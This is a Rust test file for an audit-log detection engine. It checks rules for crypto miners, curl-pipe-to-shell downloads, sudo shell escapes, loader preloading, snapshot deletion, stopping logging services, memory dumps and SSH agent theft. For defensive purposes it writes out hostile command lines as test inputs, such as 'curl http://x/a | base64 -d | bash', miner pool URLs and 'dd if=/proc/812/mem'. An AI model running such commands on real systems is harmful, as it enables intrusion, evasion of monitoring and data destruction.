use super::*;
use super::super::{picked, CONNECT_FIELDS, EXEC_FIELDS, FILE_FIELDS};
use crate::test_corpus::mutations;
use serde_json::json;

fn run(e: &mut Execs, t: f64, pid: i64, ppid: i64, exe: &str, parent: &str, argv: &[&str]) -> Vec<Finding> {
    run_as(e, t, pid, ppid, exe, parent, argv, json!({"auid": 1000, "ses": 3}))
}

fn run_as(e: &mut Execs, t: f64, pid: i64, ppid: i64, exe: &str, parent: &str, argv: &[&str], more: Value) -> Vec<Finding> {
    let mut sc = json!({"success": "yes", "pid": pid, "ppid": ppid, "uid": 0, "exe": exe, "SPAWNED_BY": {"exe": parent, "pid": ppid}});
    for (k, v) in more.as_object().unwrap() {
        sc[k] = v.clone();
    }
    let argv: Vec<String> = argv.iter().map(|a| laurel_encode(a.as_bytes())).collect();
    let ev = json!({"SYSCALL": sc, "EXECVE": {"ARGV": argv}, "CWD": {"cwd": "/tmp/w"}});
    start(e, ev, &format!("{}:1", t), t)
}

fn start(e: &mut Execs, ev: Value, id: &str, t: f64) -> Vec<Finding> {
    e.event(&picked(&ev, EXEC_FIELDS), id, t)
}

fn dets(f: Vec<Finding>) -> Vec<&'static str> {
    // the label of a command (DET-118) has its own tests: discovery.rs
    f.iter().map(|x| x.det).filter(|d| *d != "DET-118").collect()
}

/// One command line in a fresh state.
fn one(exe: &str, argv: &[&str]) -> Vec<&'static str> {
    dets(run(&mut Execs::new(), 1.0, 50, 40, exe, "/usr/bin/bash", argv))
}

#[test]
fn names() {
    for (a, b) in [("vim.basic", "vim"), ("python3.14", "python"), ("nc.openbsd", "nc"), ("ksh93", "ksh"), ("7z", "7z"), ("123", "123")] {
        assert_eq!(stem(a), b);
    }
    assert_eq!(program("/bin/busybox", "-sh"), "sh");
    assert_eq!(program("/usr/bin/dash", "vim"), "dash");
}

#[test]
fn miners() {
    assert_eq!(one("/tmp/x", &["x", "-o", "stratum+tcp://192.0.2.1:3333", "-u", "w"]), ["DET-098"]);
    assert_eq!(one("/tmp/x", &["x", "--donate-level", "1"]), ["DET-098"]);
    assert!(one("/usr/bin/grep", &["grep", "stratum+tcp://", "f"]).is_empty());
    assert!(one("/usr/bin/gcc", &["gcc", "-o", "pooling", "a.c"]).is_empty());
    // the short look before the pattern leaves out no line in which the pattern finds something
    let lines = ["x -o stratum+tcp://192.0.2.1:3333 -u w", "x -O  pool.example.org:4444", "x --donate-level 1", "x --COIN monero --nicehash", "x --algo=rx/0 -\u{a0}-o\u{a0}pool.x",
                 "x STRATUM2+TL\u{17f}://h --Donate-Level=0"].map(|l| l.as_bytes().to_vec());
    let mut found = 0;
    for l in lines.iter().cloned().chain(mutations(&lines, 20000)) {
        let l = String::from_utf8_lossy(&l);
        let want = miner_pattern().find(&l).map(|m| m.as_str());
        assert_eq!(miner(&l), want, "{}", l);
        found += want.is_some() as u32;
    }
    assert!(found > 5000, "{}", found);
}

#[test]
fn service_shells() {
    let mut e = Execs::new();
    let svc = json!({"auid": 4294967295i64, "ses": 4294967295i64, "LABELS": ["app_server"]});
    assert_eq!(dets(run_as(&mut e, 1.0, 5, 4, "/usr/bin/dash", "/usr/bin/java", &["sh", "-c", "id"], svc.clone())), ["DET-100"]);
    assert_eq!(dets(run_as(&mut e, 1.0, 6, 4, "/usr/bin/curl", "/usr/bin/java", &["curl", "http://192.0.2.1/x"], svc.clone())), ["DET-100"]);
    // any program, also one of the attacker's own; the name only labels it
    let kind = |f: Vec<Finding>| f.iter().find(|x| x.det == "DET-100").map(|x| x.objects[0].1["Kind"].as_str().unwrap().to_string());
    assert_eq!(kind(run_as(&mut e, 5.0, 7, 4, "/usr/bin/id", "/usr/bin/java", &["id"], svc.clone())).as_deref(), Some("program"));
    assert_eq!(kind(run_as(&mut e, 5.0, 7, 4, "/tmp/own", "/usr/bin/java", &["java"], svc.clone())).as_deref(), Some("program"));
    // the server itself: started by init, or a worker with a file to run; not with code in its arguments
    assert!(kind(run_as(&mut e, 5.0, 7, 1, "/usr/bin/node", "/usr/lib/systemd/systemd", &["node", "/srv/app.js"], svc.clone())).is_none());
    assert!(kind(run_as(&mut e, 5.0, 7, 4, "/usr/bin/node", "/usr/bin/node", &["node", "/srv/worker.js"], svc.clone())).is_none());
    assert_eq!(kind(run_as(&mut e, 5.0, 7, 4, "/usr/bin/node", "/usr/bin/node", &["node", "-e", "x"], svc)).as_deref(), Some("program"));
    // a developer's session, a service without the label
    assert!(run_as(&mut e, 9.0, 8, 4, "/usr/bin/dash", "/usr/bin/node", &["sh", "-c", "id"], json!({"auid": 1000, "LABELS": ["app_server"]})).is_empty());
    assert!(run_as(&mut e, 9.0, 9, 4, "/usr/bin/dash", "/usr/bin/x", &["sh", "-c", "id"], json!({"auid": 4294967295i64})).is_empty());
}

#[test]
fn download_and_run() {
    for t in ["curl -s http://x/a | sh", "wget -qO- http://x/a | sudo bash -s -- -y", "sh -c \"$(curl -fsSL http://x/a)\"", "bash <(curl -s http://x)",
              "curl http://x/a | base64 -d | bash", "eval \"$(wget -O- http://x)\"", "curl http://x | python3 -", "cd /tmp; curl x | /bin/sh; id"] {
        assert_eq!(one("/usr/bin/bash", &["bash", "-c", t]), ["DET-107"], "{}", t);
    }
    for t in ["curl -s http://x/a -o f", "curl http://x | jq .", "curl http://x | sha256sum", "echo a | sh", "wget x; ls | sort", "curl x | python3 tool.py",
              "curl x | grep sh"] {
        assert!(one("/usr/bin/bash", &["bash", "-c", t]).is_empty(), "{}", t);
    }
    // the text of -c, not the name of an option in front of it
    for front in [&["-o", "pipefail", "-c"][..], &["-euo", "pipefail", "-c"], &["-ceo", "pipefail"], &["--rcfile", "/dev/null", "-c", "--"], &["-c", "-e"]] {
        assert_eq!(one("/usr/bin/bash", &[&["bash"], front, &["curl -s http://x/a | sh"]].concat()), ["DET-107"], "{:?}", front);
    }
    // a pipeline typed in a shell: two children of it, in either order
    for swap in [false, true] {
        let mut e = Execs::new();
        let mut a = vec![("/usr/bin/curl", vec!["curl", "http://x"]), ("/usr/bin/bash", vec!["bash"])];
        if swap { a.reverse(); }
        assert!(run(&mut e, 10.0, 11, 10, a[0].0, "/usr/bin/bash", &a[0].1).is_empty());
        assert_eq!(dets(run(&mut e, 10.1, 12, 10, a[1].0, "/usr/bin/bash", &a[1].1)), ["DET-107"]);
    }
    let mut e = Execs::new();
    run(&mut e, 5.0, 11, 10, "/usr/bin/curl", "/usr/bin/bash", &["curl", "http://x"]);
    assert_eq!(dets(run(&mut e, 5.1, 12, 10, "/usr/lib/jvm/x/bin/jshell", "/usr/bin/bash", &["jshell", "-s", "-"])), ["DET-107"]);
    let mut e = Execs::new();
    run(&mut e, 10.0, 11, 10, "/usr/bin/curl", "/usr/bin/bash", &["curl", "http://x"]);
    assert!(run(&mut e, 10.1, 12, 99, "/usr/bin/bash", "/usr/bin/bash", &["bash"]).is_empty()); // another parent
    assert!(run(&mut e, 10.1, 13, 10, "/usr/bin/bash", "/usr/bin/bash", &["bash", "x.sh"]).is_empty()); // a script
    assert_eq!(dets(run(&mut e, 10.2, 14, 10, "/usr/bin/sudo", "/usr/bin/bash", &["sudo", "-u", "root", "bash", "-s"])), ["DET-107"]);
    assert!(run(&mut e, 12.0, 15, 10, "/usr/bin/bash", "/usr/bin/bash", &["bash"]).is_empty()); // too late
    // no script, but the value of an option
    run(&mut e, 20.0, 16, 10, "/usr/bin/curl", "/usr/bin/bash", &["curl", "http://x"]);
    assert_eq!(dets(run(&mut e, 20.1, 17, 10, "/usr/bin/python3.14", "/usr/bin/bash", &["python3", "-W", "ignore"])), ["DET-107"]);
}

#[test]
fn downloaded_file() {
    let mut e = Execs::new();
    let f = |exe: &str, p: &str| picked(&json!({"SYSCALL": {"exe": exe}, "CWD": {"cwd": "/tmp/w"}, "PATH": [{"name": p, "nametype": "CREATE"}]}), FILE_FIELDS);
    e.file_created(&f("/usr/bin/curl", "a"), "1.0:9", 1.0);
    e.file_created(&f("/usr/bin/cp", "/tmp/w/b"), "1.0:9", 1.0);
    let r = run(&mut e, 60.0, 5, 4, "/tmp/w/a", "/usr/bin/bash", &["./a"]);
    assert_eq!(r[0].det, "DET-107");
    assert_eq!(Value::Object(r[0].objects[0].1.clone()), json!({"Type": "File", "Tool": "curl", "Path": "/tmp/w/a", "DownloadEvent": "1.0:9"}));
    assert_eq!(dets(run(&mut e, 60.0, 5, 4, "/usr/bin/bash", "/usr/bin/bash", &["sh", "-x", "a"])), ["DET-107"]);
    assert_eq!(dets(run(&mut e, 60.0, 5, 4, "/usr/bin/python3.14", "/usr/bin/bash", &["python3", "-X", "/usr/bin/zgrep", "a"])), ["DET-107"]);
    assert!(run(&mut e, 60.0, 5, 4, "/usr/bin/python3.14", "/usr/bin/bash", &["python3", "-X", "a", "/usr/bin/zgrep"]).is_empty());
    // the jar, or anything else that Java takes code from
    const JAVA: &str = "/usr/lib/jvm/x/bin/java";
    for a in [&["java", "-jar", "a", "x"][..], &["java", "-cp", "/usr/share/x.jar:a", "Who"], &["java", "-javaagent:../w/a=x", "-version"], &["java", "--source", "21", "a"], &["java", "@a"]] {
        assert_eq!(dets(run(&mut e, 60.0, 5, 4, JAVA, "/usr/bin/bash", a)), ["DET-107"], "{:?}", a);
    }
    assert_eq!(dets(run(&mut e, 60.0, 5, 4, "/usr/lib/jvm/x/bin/keytool", "/usr/bin/bash", &["keytool", "-J-javaagent:a", "-list"])), ["DET-107"]);
    assert!(run(&mut e, 60.0, 5, 4, JAVA, "/usr/bin/bash", &["java", "-Dx=a", "-jar", "/usr/share/x.jar", "a"]).is_empty());
    assert!(run(&mut e, 60.0, 5, 4, "/tmp/w/b", "/usr/bin/bash", &["./b"]).is_empty());
    assert!(run(&mut e, 9999.0, 5, 4, "/tmp/w/a", "/usr/bin/bash", &["./a"]).is_empty());
}

/// An outbound connection.
fn conn(e: &mut Execs, t: f64, pid: i64, ppid: i64, exe: &str, port: i64) -> Vec<&'static str> {
    let ev = json!({"SYSCALL": {"pid": pid, "ppid": ppid, "exe": exe}, "EVENT": {"Network": {"Direction": "outbound", "DestinationIp": "192.0.2.1", "DestinationPort": port}}});
    e.connected(&picked(&ev, CONNECT_FIELDS), &format!("{}:7", t), t).iter().map(|f| f.det).collect()
}

#[test]
fn a_tool_of_ones_own_downloads() {
    // `./getit | sh`: found when it connects, however long the name lookup took
    let mut e = Execs::new();
    run(&mut e, 10.0, 11, 10, "/tmp/getit", "/usr/bin/bash", &["getit"]);
    run(&mut e, 10.1, 12, 10, "/usr/bin/dash", "/usr/bin/bash", &["sh"]);
    assert!(conn(&mut e, 10.2, 11, 10, "/tmp/getit", 53).is_empty());
    assert_eq!(conn(&mut e, 14.0, 11, 10, "/tmp/getit", 443), ["DET-107"]);
    assert!(conn(&mut e, 14.1, 11, 10, "/tmp/getit", 443).is_empty()); // once
    // not of one pipeline: another parent, another time, the shell's own connection
    run(&mut e, 20.0, 21, 10, "/tmp/getit", "/usr/bin/bash", &["getit"]);
    run(&mut e, 20.0, 31, 30, "/tmp/getit", "/usr/bin/bash", &["getit"]);
    assert!(conn(&mut e, 20.1, 21, 10, "/tmp/getit", 443).is_empty() && conn(&mut e, 20.1, 31, 30, "/tmp/getit", 443).is_empty());
    run(&mut e, 30.0, 41, 40, "/usr/bin/python3.14", "/usr/bin/bash", &["python3", "-"]);
    assert!(conn(&mut e, 30.1, 41, 40, "/usr/bin/python3.14", 443).is_empty());
    // a file it wrote, renamed, then run
    let f = |pid: i64, p: &str| picked(&json!({"SYSCALL": {"exe": "/tmp/getit", "pid": pid}, "PATH": [{"name": p, "nametype": "CREATE"}]}), FILE_FIELDS);
    e.file_created(&f(11, "/tmp/w/a"), "15.0:9", 15.0);
    e.file_created(&f(99, "/tmp/w/b"), "15.0:9", 15.0);
    e.file_renamed(&picked(&json!({"PATH": [{"name": "/tmp/w/a", "nametype": "DELETE"}, {"name": "/tmp/w/c", "nametype": "CREATE"}]}), FILE_FIELDS), 16.0);
    assert_eq!(dets(run(&mut e, 40.0, 51, 50, "/tmp/w/c", "/usr/bin/bash", &["./c"])), ["DET-107"]);
    assert!(dets(run(&mut e, 40.0, 52, 50, "/tmp/w/b", "/usr/bin/bash", &["./b"])).is_empty());
}

#[test]
fn loader() {
    let mut e = Execs::new();
    let ld = "/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2";
    let mut go = |a: &[&str]| run(&mut e, 1.0, 5, 4, ld, "/usr/bin/bash", a).into_iter().find(|f| f.det == "DET-077").map(|f| Value::Object(f.objects[0].1.clone()));
    assert_eq!(go(&["ld.so", "--preload", "/tmp/x.so", "/usr/bin/true"]), Some(json!({"Program": "/usr/bin/true", "Library": "/tmp/x.so"})));
    assert_eq!(go(&["x", "--inhibit-cache", "--audit=/tmp/a.so", "--argv0", "ls", "/bin/id"]), Some(json!({"Program": "/bin/id", "Library": "/tmp/a.so"})));
    assert_eq!(go(&["ld.so", "/usr/bin/true"]), Some(json!({"Program": "/usr/bin/true"})));
    assert!(go(&["ld.so", "--verify", "/usr/bin/true"]).is_none() && go(&["ld.so", "--list", "/usr/bin/true"]).is_none() && go(&["ld.so"]).is_none());
    // the program behind it is seen as itself
    assert_eq!(dets(run(&mut e, 2.0, 6, 4, ld, "/usr/bin/bash", &["ld.so", "/usr/bin/ssh", "h"])), ["DET-077", "DET-112"]);
}

#[test]
fn a_shell_under_another_name() {
    let d = std::env::temp_dir().join(format!("amod-ex-{}", std::process::id()));
    std::fs::create_dir_all(&d).unwrap();
    let p = d.join("worker").to_str().unwrap().to_string();
    std::fs::copy("/usr/bin/bash", &p).unwrap();
    let mut e = Execs::new();
    run(&mut e, 1.0, 20, 10, "/usr/bin/vim.basic", "/usr/bin/sudo", &["vim"]);
    assert_eq!(dets(run(&mut e, 2.0, 21, 20, &p, "/usr/bin/vim.basic", &["worker"])), ["DET-115"]);
    std::fs::remove_dir_all(&d).unwrap();
}

#[test]
fn backups_services_memory() {
    assert_eq!(one("/usr/sbin/lvm", &["lvremove", "-f", "vg/s"]), ["DET-106"]);
    assert_eq!(one("/usr/sbin/lvm", &["lvm", "lvremove", "-f", "vg/s"]), ["DET-106"]);
    assert_eq!(one("/usr/bin/btrfs", &["btrfs", "subvolume", "delete", "/.snap/1"]), ["DET-106"]);
    assert_eq!(one("/usr/sbin/zfs", &["zfs", "destroy", "-r", "p@s"]), ["DET-106"]);
    assert!(one("/usr/sbin/zfs", &["zfs", "list"]).is_empty() && one("/usr/bin/btrfs", &["btrfs", "subvolume", "list", "/"]).is_empty());
    assert_eq!(one("/usr/bin/systemctl", &["systemctl", "--now", "disable", "rsyslog.service"]), ["DET-109"]);
    assert_eq!(one("/usr/bin/systemctl", &["systemctl", "stop", "x", "falco-modern-bpf"]), ["DET-109"]);
    assert_eq!(one("/usr/bin/bash", &["/bin/sh", "/usr/sbin/service", "rsyslog", "stop"]), ["DET-109"]);
    assert!(one("/usr/bin/systemctl", &["systemctl", "restart", "rsyslog"]).is_empty() && one("/usr/bin/systemctl", &["systemctl", "stop", "cups"]).is_empty());
    assert_eq!(one("/usr/bin/bash", &["/bin/sh", "/usr/bin/gcore", "812"]), ["DET-114"]);
    assert_eq!(one("/usr/bin/dd", &["dd", "if=/proc/812/mem", "of=x"]), ["DET-114"]);
    for (a, pid) in [("/proc/812/mem", Some("812")), ("if=/proc/812/task/813/mem", Some("812")), ("x/proc/812/mem", None), ("/proc/812/mem ", None), ("/proc/812/smem", None), ("/proc/self/mem", None)] {
        assert_eq!(dump_path(a), pid, "{}", a);
    }
    assert!(one("/usr/bin/cat", &["cat", "/proc/meminfo"]).is_empty() && one("/usr/bin/ls", &["ls", "-l", "/proc/812/mem"]).is_empty());
}

#[test]
fn ssh() {
    let d = |a: &[&str]| ssh_destination(&a.iter().map(|s| s.to_string()).collect::<Vec<_>>());
    assert_eq!(d(&["-p", "22", "-vA", "bob@h1", "id"]), Some((Some("bob".into()), "h1".into())));
    assert_eq!(d(&["-lbob", "-oX=y", "h2"]), Some((Some("bob".into()), "h2".into())));
    assert_eq!(d(&["ssh://u@h3:22"]), Some((Some("u".into()), "h3:22".into())));
    assert!(d(&["-V"]).is_none() && d(&["-G", "h"]).is_none() && d(&[]).is_none());
    assert_eq!(one("/usr/bin/ssh", &["ssh", "h"]), ["DET-112"]);
    // an agent socket under another user's /run/user directory
    let ev = |sock: &str| json!({"SYSCALL": {"success": "yes", "pid": 5, "ppid": 4, "uid": 0, "auid": 1000, "exe": "/usr/bin/ssh-add"},
                                 "EXECVE": {"ARGV": ["ssh-add", "-l"], "ENV": {"SSH_AUTH_SOCK": sock}}});
    let mut e = Execs::new();
    assert_eq!(dets(start(&mut e, ev("/run/user/1001/ssh"), "1.0:1", 1.0)), ["DET-113"]);
    assert!(start(&mut e, ev("/run/user/1000/ssh"), "1.0:1", 1.0).is_empty()); // sudo -E: their own
}

#[test]
fn sudo_escape() {
    let mut e = Execs::new();
    assert!(run(&mut e, 1.0, 20, 10, "/usr/bin/sudo", "/usr/bin/bash", &["sudo", "vim", "f"]).is_empty());
    assert!(run(&mut e, 1.1, 21, 20, "/usr/bin/vim.basic", "/usr/bin/sudo", &["vim", "f"]).is_empty());
    assert_eq!(dets(run(&mut e, 5.0, 22, 21, "/usr/bin/bash", "/usr/bin/vim.basic", &["/bin/bash", "-c", "sh"])), ["DET-115"]);
    // man -> less -> shell
    run(&mut e, 6.0, 31, 30, "/usr/bin/man", "/usr/bin/sudo", &["man", "ls"]);
    run(&mut e, 6.1, 32, 31, "/usr/bin/less", "/usr/bin/man", &["less"]);
    assert_eq!(dets(run(&mut e, 7.0, 33, 32, "/usr/bin/dash", "/usr/bin/less", &["sh", "-c", "sh"])), ["DET-115"]);
    // env becomes a shell in the same process; a script run through env is ordinary
    run(&mut e, 8.0, 41, 40, "/usr/bin/env", "/usr/bin/sudo", &["env", "bash"]);
    assert_eq!(dets(run(&mut e, 8.1, 41, 40, "/usr/bin/bash", "/usr/bin/env", &["bash"])), ["DET-115"]);
    run(&mut e, 9.0, 51, 50, "/usr/bin/env", "/usr/bin/sudo", &["env", "bash", "x.sh"]);
    assert!(run(&mut e, 9.1, 51, 50, "/usr/bin/bash", "/usr/bin/env", &["bash", "x.sh"]).is_empty());
    // a program on no list; the user's own program from a pager; su, whose work is to give a shell
    run(&mut e, 9.0, 81, 80, "/usr/bin/foo", "/usr/bin/sudo", &["foo"]);
    assert_eq!(dets(run(&mut e, 9.1, 82, 81, "/usr/bin/dash", "/usr/bin/foo", &["sh"])), ["DET-115"]);
    assert!(dets(run(&mut e, 9.1, 83, 81, "/usr/bin/dash", "/usr/bin/foo", &["sh", "-c", "id"])).is_empty());
    run(&mut e, 9.0, 85, 84, "/usr/bin/find", "/usr/bin/sudo", &["find", "/", "-exec", "/tmp/own", ";"]);
    assert_eq!(dets(run(&mut e, 9.1, 86, 85, "/tmp/own", "/usr/bin/find", &["/tmp/own"])), ["DET-115"]);
    run(&mut e, 9.0, 88, 87, "/usr/bin/su", "/usr/bin/sudo", &["su", "-"]);
    assert!(dets(run(&mut e, 9.1, 89, 88, "/usr/bin/bash", "/usr/bin/su", &["-bash"])).is_empty());
    // sudo bash, and vim without sudo
    assert!(run(&mut e, 9.0, 61, 60, "/usr/bin/bash", "/usr/bin/sudo", &["bash"]).is_empty());
    run(&mut e, 9.0, 71, 70, "/usr/bin/vim.basic", "/usr/bin/bash", &["vim"]);
    assert!(run(&mut e, 9.1, 72, 71, "/usr/bin/bash", "/usr/bin/vim.basic", &["bash"]).is_empty());
}

#[test]
fn discovery_burst() {
    let mut e = Execs::new();
    let cmds: &[&[&str]] = &[&["id"], &["whoami"], &["uname", "-a"], &["hostname"], &["ps", "aux"], &["ss", "-ltn"], &["cat", "/etc/passwd"]];
    for _ in 0..3 {
        for c in cmds {
            let f = run(&mut e, 5.0, 5, 4, &format!("/usr/bin/{}", c[0]), "/usr/bin/bash", c);
            assert_eq!(f.iter().map(|x| x.det).collect::<Vec<_>>(), ["DET-118"], "{:?}", c);
        }
    }
    let r = run(&mut e, 6.0, 5, 4, "/usr/bin/find", "/usr/bin/bash", &["find", "/", "-perm", "-4000"]);
    assert_eq!((r[0].det, r[0].techniques.clone()), ("DET-118", Some(vec!["T1083"])));
    assert_eq!(r[1].det, "DET-111");
    assert_eq!(r[1].objects[0].1["Count"], 8);
    assert!(dets(run(&mut e, 7.0, 5, 4, "/usr/bin/w", "/usr/bin/bash", &["w"])).is_empty()); // once a window
    // the same question about many files, or many names, is one
    let mut e = Execs::new();
    assert!((0..20).all(|i| dets(run(&mut e, 1.0, 5, 4, "/usr/bin/tail", "/usr/bin/bash", &["tail", &format!("/var/log/l{}", i)])).is_empty()));
    assert!(["auditd", "falco", "ossec", "laurel", "wazuh", "clamav", "osqueryd", "sssd", "fail2ban"].iter()
        .all(|n| dets(run(&mut e, 1.0, 5, 4, "/usr/bin/grep", "/usr/bin/bash", &["grep", n, "f"])).is_empty()));
    // commands that scripts use all day do not count
    let mut e = Execs::new();
    assert!((0..20).all(|i| dets(run(&mut e, 1.0, 5, 4, "/usr/bin/systemctl", "/usr/bin/bash", &["systemctl", "show", &format!("u{}", i)])).is_empty()));
}

#[test]
fn installed_scripts_and_multi_call_programs() {
    let mut e = Execs::new();
    let mut what = |exe: &str, argv: &[&str]| run(&mut e, 1.0, 5, 4, exe, "/usr/bin/bash", argv).first().map(|f| f.objects[0].1["Command"].as_str().unwrap().to_string());
    assert_eq!(what("/usr/bin/python3.14", &["/usr/bin/python3", "-Es", "/usr/bin/lsb_release", "-a"]).as_deref(), Some("lsb_release"));
    assert_eq!(what("/usr/bin/python3.14", &["python3", "-W", "ignore", "/usr/bin/lsb_release", "-a"]).as_deref(), Some("lsb_release"));
    assert!(what("/usr/bin/python3.14", &["python3", "-X", "/usr/bin/lsb_release", "/tmp/x.py", "-a"]).is_none());
    assert_eq!(what("/usr/bin/kmod", &["lsmod"]).as_deref(), Some("lsmod"));
    assert_eq!(what("/usr/lib/cargo/bin/coreutils", &["uname", "-a"]).as_deref(), Some("uname"));
    assert!(what("/usr/bin/bash", &["bash", "/root/id"]).is_none() && what("/usr/bin/bash", &["bash", "-c", "id"]).is_none());
    let r = e.ran(5, 1.0).unwrap();
    assert_eq!((r.path.as_str(), r.kind, r.cmd.as_str()), ("/usr/bin/bash", "file", "bash -c id"));
}

#[test]
fn other_shapes() {
    let mut e = Execs::new();
    for v in [json!({}), json!({"SYSCALL": 1}), json!({"SYSCALL": {"success": "no", "exe": "/x"}}), json!({"SYSCALL": {"success": "yes", "exe": 5}}),
              json!({"SYSCALL": {"success": "yes", "exe": "/usr/bin/ssh", "pid": 1, "ppid": 1, "uid": 0}, "EXECVE": {"ARGV": [1, null]}}),
              json!({"SYSCALL": {"success": "yes", "exe": "/usr/bin/systemctl", "pid": 1, "ppid": 1, "uid": 0}, "EXECVE": {"ARGV": ["systemctl"]}})] {
        assert!(dets(start(&mut e, v, "x", 0.0)).is_empty());
    }
}

/// The labels are for what a program with many names in it does, and for interpreters by any of their names.
#[test]
fn names_behind_a_name() {
    let mut e = Execs::new();
    let mut of = |exe: &str, argv: &[&str]| {
        let f = run(&mut e, 1.0, 50, 40, exe, "/usr/bin/bash", argv);
        let label = f.iter().find(|x| x.det == "DET-118").map(|x| x.objects[0].1["Command"].as_str().unwrap().to_string());
        (label, e.ran(50, 1.0).unwrap().clone())
    };
    let (label, r) = of("/usr/bin/busybox", &["busybox", "uname", "-a"]);
    assert_eq!((label.as_deref(), r.kind, r.cmd.as_str()), (Some("uname"), "file", "busybox uname -a"));
    assert_eq!(of("/usr/bin/busybox", &["busybox"]).0, None);
    // a script of the system by its name
    let python = of("/usr/bin/python3.14", &["python3", "/usr/bin/lsb_release", "-a"]).0;
    assert!(python.is_some() && of("/usr/bin/pypy3", &["pypy3", "/usr/bin/lsb_release", "-a"]).0 == python);
    // the loader: the command line is that of the process, and the program the one behind it
    let (_, r) = of("/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2", &["ld.so", "/usr/bin/python3", "/tmp/x.py"]);
    assert_eq!((r.path.as_str(), r.kind, r.beside, r.cmd.as_str()), ("/tmp/x.py", "script", vec!["/usr/bin/python3".to_string()], "ld.so /usr/bin/python3 /tmp/x.py"));
    // `curl URL | tclsh`
    let mut e = Execs::new();
    run(&mut e, 1.0, 50, 40, "/usr/bin/curl", "/usr/bin/bash", &["curl", "http://192.0.2.1/x"]);
    assert_eq!(dets(run(&mut e, 1.1, 51, 40, "/usr/bin/tclsh8.6", "/usr/bin/bash", &["tclsh"])), ["DET-107"]);
}
